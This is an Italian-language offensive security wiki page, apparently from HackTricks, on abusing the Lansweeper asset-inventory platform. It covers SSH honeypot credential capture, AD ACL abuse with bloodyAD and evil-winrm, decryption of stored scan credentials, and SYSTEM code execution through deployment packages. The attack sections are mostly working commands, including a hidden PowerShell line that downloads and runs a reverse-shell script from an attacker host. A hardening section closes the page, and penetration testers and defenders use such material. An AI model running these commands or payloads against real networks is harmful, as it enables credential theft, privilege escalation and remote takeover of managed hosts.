# <span class="translation-source-anchor" id="lansweeper-abuse-credential-harvesting-secrets-decryption-and-deployment-rce"></span>Abuso di Lansweeper: raccolta di credenziali, decrittazione di segreti ed esecuzione di codice remota tramite distribuzione

{{#include ../../banners/hacktricks-training.md}}

Lansweeper è una piattaforma di rilevamento e inventario degli asset IT, comunemente distribuita su Windows e integrata con Active Directory. Le credenziali configurate in Lansweeper vengono usate dai suoi motori di scansione per autenticarsi sugli asset tramite protocolli come SSH, SMB/WMI e WinRM. Le configurazioni errate consentono spesso:

- L'intercettazione delle credenziali reindirizzando una destinazione di scansione verso un host controllato dall'attaccante (honeypot)
- L'abuso degli ACL di AD esposti dai gruppi associati a Lansweeper per ottenere l'accesso remoto
- La decrittazione sul sistema delle informazioni segrete configurate in Lansweeper (stringhe di connessione e credenziali di scansione memorizzate)
- L'esecuzione di codice sugli endpoint gestiti tramite la funzionalità Deployment (spesso con privilegi SYSTEM)

Questa pagina riepiloga flussi operativi e comandi pratici che gli attaccanti possono usare per sfruttare questi comportamenti durante gli incarichi.

## <span class="translation-source-anchor" id="1-harvest-scanning-credentials-via-honeypot-ssh-example"></span>1) Raccolta di credenziali di scansione tramite honeypot (esempio SSH)

Idea: crea una destinazione di scansione che punti al tuo host e associagli le credenziali di scansione esistenti. Quando la scansione viene eseguita, Lansweeper tenterà di autenticarsi con tali credenziali e il tuo honeypot le acquisirà.<sup>[[1]](#references)</sup>

Panoramica dei passaggi (interfaccia web):
- Scansione → Destinazioni di scansione → Aggiungi destinazione di scansione
  - Tipo: Intervallo IP (o IP singolo) = il tuo IP VPN
  - Configura una porta SSH raggiungibile (ad es. 2022 se la 22 è bloccata)
  - Disattiva la pianificazione e prevedi di avviare la scansione manualmente
- Scansione → Credenziali di scansione → verifica che siano presenti credenziali Linux/SSH; associale alla nuova destinazione (abilitale tutte, se necessario)
- Fai clic su “Scansiona ora” nella destinazione
- Avvia un honeypot SSH e recupera il nome utente e la password tentati

Esempio con sshesame:<sup>[[2]](#references)</sup>

```yaml
# sshesame.yaml
server:
  listen_address: 0.0.0.0:2022
```

```bash
# Prefer a current release/container; the package in Debian-derived repositories may be stale
sshesame -config sshesame.yaml

# Or run the maintained container image
docker run --rm -it -p 2022:2022 \
  -v "$PWD/sshesame.yaml:/config.yaml:ro" ghcr.io/jaksi/sshesame
# Expect client banner similar to RebexSSH and cleartext creds
# authentication for user "svc_inventory_lnx" with password "<password>" accepted
# connection with client version "SSH-2.0-RebexSSH_5.0.x" established
```

Verifica le credenziali acquisite sui servizi del DC:

```bash
# SMB/LDAP/WinRM checks (NetExec)
netexec smb   inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec ldap  inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Note
- Gli altri protocolli non sono equivalenti: un listener SMB/WinRM normalmente riceve una risposta alla challenge NTLM anziché una password in chiaro. La possibilità di decifrarla o inoltrarla dipende dalle protezioni del protocollo negoziato; consulta [attacchi di avvelenamento della rete e di relay](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md). L'autenticazione SSH tramite password è solitamente il caso più semplice in cui ottenere credenziali in chiaro.
- L'autenticazione SSH con chiave pubblica espone al server il nome utente e l'impronta della chiave pubblica, **non** la chiave privata né la relativa passphrase. Recupera le credenziali associate alla chiave dal server Lansweeper compromesso, invece di aspettarti che un honeypot le riveli.<sup>[[2]](#references)</sup>
- Molti scanner si identificano con banner client distintivi (ad es. RebexSSH) e tentano comandi innocui (uname, whoami, ecc.).

### <span class="translation-source-anchor" id="credential-selection-order-matters"></span>L’ordine di selezione delle credenziali è importante

In caso di nuova scansione, Lansweeper ritenta prima la credenziale che ha avuto successo l’ultima volta per quell’asset, poi le credenziali mappate esplicitamente nell’ordine configurato e infine la credenziale globale dello stesso tipo. Un honeypot che accetta la prima autenticazione tramite password normalmente non rileverà quindi le credenziali di fallback successive; durante una verifica autorizzata del percorso delle credenziali, registra e rifiuta i tentativi se l’obiettivo è verificare l’intera sequenza di fallback.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="2-ad-acl-abuse-gain-remote-access-by-adding-yourself-to-an-app-admin-group"></span>2) Abuso delle ACL di AD: ottieni accesso remoto aggiungendoti a un gruppo di amministratori delle app

Usa BloodHound per enumerare i diritti effettivi dell’account compromesso. Una scoperta comune è un gruppo specifico dello scanner o dell’applicazione (ad es. “Lansweeper Discovery”) che dispone di GenericAll su un gruppo privilegiato (ad es. “Lansweeper Admins”). Se il gruppo privilegiato è anche membro di “Remote Management Users”, WinRM diventa disponibile non appena ci aggiungiamo.<sup>[[1]](#references)[[5]](#references)</sup>

Esempi di raccolta:

```bash
# NetExec collection with LDAP
netexec ldap inventory.sweep.vl -u svc_inventory_lnx -p '<password>' --bloodhound -c All --dns-server <DC_IP>

# RustHound-CE collection (zip for BH CE import)
rusthound-ce --domain sweep.vl -u svc_inventory_lnx -p '<password>' -c All --zip
```

Sfrutta GenericAll sul gruppo con BloodyAD (Linux):<sup>[[4]](#references)</sup>

```bash
# Add our user into the target group
bloodyAD --host inventory.sweep.vl -d sweep.vl -u svc_inventory_lnx -p '<password>' \
  add groupMember "Lansweeper Admins" svc_inventory_lnx

# Confirm WinRM access if the group grants it
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Poi ottieni una shell interattiva:

```bash
evil-winrm -i inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Suggerimento: le operazioni Kerberos sono sensibili all’orario. Se ricevi KRB_AP_ERR_SKEW, sincronizza prima l’orario con il DC:

```bash
sudo ntpdate <dc-fqdn-or-ip>   # or rdate -n <dc-ip>
```

## <span class="translation-source-anchor" id="3-decrypt-lansweeper-configured-secrets-on-the-host"></span>3) Decifrare i segreti configurati in Lansweeper sull’host

Sul server Lansweeper, il sito ASP.NET in genere archivia una stringa di connessione crittografata e una chiave simmetrica usata dall’applicazione. Con un accesso locale adeguato, puoi decifrare la stringa di connessione al DB e poi estrarre le credenziali di scansione archiviate.<sup>[[1]](#references)</sup>

Posizioni tipiche:
- Configurazione web: `C:\Program Files (x86)\Lansweeper\Website\web.config`
  - `<connectionStrings configProtectionProvider="DataProtectionConfigurationProvider">` … `<EncryptedData>…`
- Chiave dell’applicazione: `C:\Program Files (x86)\Lansweeper\Key\Encryption.txt`

Usa SharpLansweeperDecrypt per automatizzare la decifratura e l’estrazione delle credenziali archiviate. Senza argomenti, l’eseguibile corrente decifra `web.config`, si connette al database ed estrae tutte le credenziali di scansione configurate; `-e` supporta anche la decifratura offline/manuale quando si dispone già di un valore crittografato e del file della chiave:<sup>[[3]](#references)</sup>

```powershell
# Automatic: use the default web.config and Encryption.txt locations
.\SharpLansweeperDecrypt.exe

# Manual: decrypt one database value with an explicit key file
.\SharpLansweeperDecrypt.exe -e '<encrypted-base64-value>' `
  -p 'C:\Program Files (x86)\Lansweeper\Key\Encryption.txt'

# The repository also provides LansweeperDecrypt.ps1 when loading .NET tooling is unsuitable
powershell -ExecutionPolicy Bypass -File .\LansweeperDecrypt.ps1
```

L’output previsto include i dettagli di connessione al DB e le credenziali di scansione in testo normale, come gli account Windows e Linux utilizzati nell’intero ambiente. Spesso dispongono di privilegi locali elevati sugli host del dominio:

```text
Inventory Windows  SWEEP\svc_inventory_win  <StrongPassword!>
Inventory Linux    svc_inventory_lnx        <StrongPassword!>
```

Usa le credenziali di scansione Windows recuperate per ottenere accesso privilegiato:

```bash
netexec winrm inventory.sweep.vl -u svc_inventory_win -p '<StrongPassword!>'
# Typically local admin on the Lansweeper-managed host; often Administrators on DCs/servers
```

## <span class="translation-source-anchor" id="4-lansweeper-deployment--system-rce"></span>4) Distribuzione Lansweeper → RCE come SYSTEM

In qualità di membro di “Lansweeper Admins”, l’interfaccia web espone le sezioni Deployment e Configuration. In Distribuzione → Pacchetti di distribuzione, puoi creare pacchetti che eseguono comandi arbitrari sugli asset di destinazione. Lansweeper usa una credenziale di scansione amministrativa per accedere all'Utilità di pianificazione e a `C$` del computer di destinazione, quindi crea un'attività per la distribuzione. Quando il pacchetto usa la modalità di esecuzione **Account di sistema** , il payload viene eseguito come `NT AUTHORITY\SYSTEM`; le altre modalità di esecuzione possono usare la credenziale di scansione associata o l'utente attualmente connesso, quindi verifica la modalità selezionata invece di presumere che sia SYSTEM.<sup>[[1]](#references)[[7]](#references)</sup>

Passaggi di alto livello:
- Crea un nuovo pacchetto di distribuzione che esegua un comando PowerShell o cmd su una sola riga (reverse shell, creazione di un utente e così via).
- Seleziona l'asset desiderato (ad esempio, il controller di dominio o l'host su cui è in esecuzione Lansweeper) e fai clic su Distribuisci/Esegui ora.
- Ottieni la shell come SYSTEM.

Esempi di payload (PowerShell):

```powershell
# Simple test
powershell -nop -w hidden -c "whoami > C:\Windows\Temp\ls_whoami.txt"

# Reverse shell example (adapt to your listener)
powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://<attacker>/rs.ps1')"
```

OPSEC
- Le azioni di distribuzione generano molto rumore e lasciano tracce nei log di Lansweeper e nei registri eventi di Windows. Usale con giudizio.

### <span class="translation-source-anchor" id="deployment-artifacts-and-a-second-credential-exposure-point"></span>Artefatti di distribuzione e un secondo punto di esposizione delle credenziali

Lo scanner scrive il proprio eseguibile di distribuzione in `C:\Windows\LSDeployment` tramite `C$`. I file del pacchetto vengono normalmente letti da `DefaultPackageShare$`, associato a `C:\Program Files (x86)\Lansweeper\PackageShare`, oppure da una condivisione dei pacchetti specifica per intervallo IP. È importante notare che Lansweeper documenta che la credenziale della condivisione dei pacchetti è archiviata in **forma reversibilmente crittografata nel registro di ogni computer che riceve una distribuzione**. Considera un endpoint gestito compromesso come un potenziale punto di divulgazione delle credenziali di quell'account di condivisione e, quando ricostruisci l'attività di Lansweeper, controlla la directory di distribuzione, la cronologia delle attività pianificate e le condivisioni dei pacchetti configurate.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="detection-and-hardening"></span>Rilevamento e rafforzamento della sicurezza

- Limita o rimuovi le enumerazioni SMB anonime. Monitora il ciclo dei RID e gli accessi anomali alle condivisioni di Lansweeper.
- Controlli sul traffico in uscita: blocca o limita rigorosamente le connessioni SSH/SMB/WinRM in uscita dagli host scanner. Genera avvisi per le porte non standard (ad esempio, 2022) e i banner client insoliti, come Rebex.
- Proteggi `Website\\web.config` e `Key\\Encryption.txt`. Archivia i segreti esternamente in un vault e, in caso di esposizione, ruotali. Se possibile, valuta account di servizio con privilegi minimi e gMSA.
- Monitoraggio di AD: genera avvisi per le modifiche ai gruppi correlati a Lansweeper (ad esempio, “Lansweeper Admins”, “Remote Management Users”) e per le modifiche ACL che concedono GenericAll/Write ai membri di gruppi con privilegi.
- Verifica la creazione, le modifiche e l'esecuzione dei pacchetti di distribuzione e correla le nuove attività pianificate remote con le scritture in `C:\Windows\LSDeployment`; genera avvisi per i pacchetti che avviano `cmd.exe`/`powershell.exe` o connessioni in uscita impreviste.
- Concedi alle credenziali della condivisione dei pacchetti solo l'autorizzazione **Lettura ed esecuzione** e non riutilizzarle mai per l'amministrazione. Se possibile, preferisci l'inventario basato su agenti: se tutti i computer vengono analizzati tramite un agente e il modulo di distribuzione non viene usato, Lansweeper non richiede credenziali di scansione dei computer archiviate.<sup>[[6]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="related-topics"></span>Argomenti correlati
- [Enumerazione SMB/LSA/SAMR e cycling dei RID](../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md)
- [Autenticazione Kerberos e considerazioni sullo scarto dell'orologio](kerberos-authentication.md)
- [Analisi dei percorsi con BloodHound](bloodhound.md)
- [Utilizzo di WinRM e movimento laterale](../lateral-movement/winrm.md)



## <span class="translation-source-anchor" id="references"></span>Riferimenti
- [1] [HTB: Sweep — Sfruttare la scansione di Lansweeper, le ACL di AD e i segreti per ottenere il controllo di un DC (0xdf)](https://0xdf.gitlab.io/2025/08/14/htb-sweep.html)
- [2] [sshesame (honeypot SSH)](https://github.com/jaksi/sshesame)
- [3] [SharpLansweeperDecrypt](https://github.com/Yeeb1/SharpLansweeperDecrypt)
- [4] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [5] [BloodHound CE](https://github.com/SpecterOps/BloodHound)
- [6] [Creare e mappare le credenziali di scansione — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/create-and-map-scanning-credentials)
- [7] [Requisiti di distribuzione — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/deployment-requirements)
{{#include ../../banners/hacktricks-training.md}}
